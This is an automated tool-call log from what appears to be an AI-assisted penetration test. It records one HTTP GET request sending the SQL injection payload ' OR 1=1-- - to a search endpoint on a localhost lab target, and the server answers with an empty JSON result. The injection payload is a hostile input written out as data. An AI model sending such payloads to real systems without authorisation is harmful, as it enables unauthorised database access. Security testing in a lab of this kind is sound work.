# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-3
- **Identifier**: sqli_search_param_test
- **Call ID**: 3JGIy0lfisMfPonoCNzc6HGXaDv

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g'
https: auto
method: GET
query-params: query=' OR 1=1-- -
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32855/api/search_restaurants.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32855/api/search_restaurants.php)
[info] request packet (265 bytes):
GET /api/search_restaurants.php?query=%27+OR+1%3D1--+- HTTP/1.1
Host: 127.0.0.1:32855
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g


[info] remote 127.0.0.1:32855 is open
[info] dns: 188ns, connect: 247.154µs, server: 3.021338ms, total: 3.687422ms
[info] response: HTTP/1.1 200 OK (body size: 27)
[info] response packet [size:167] saved to /home/djx/yakit-projects/temp/http-response-3587619619.txt
[info] response packet (167 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:33:48 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: application/json
Content-Length: 27


{"success":true,"data":[]}
``````````

## STDERR

(empty)
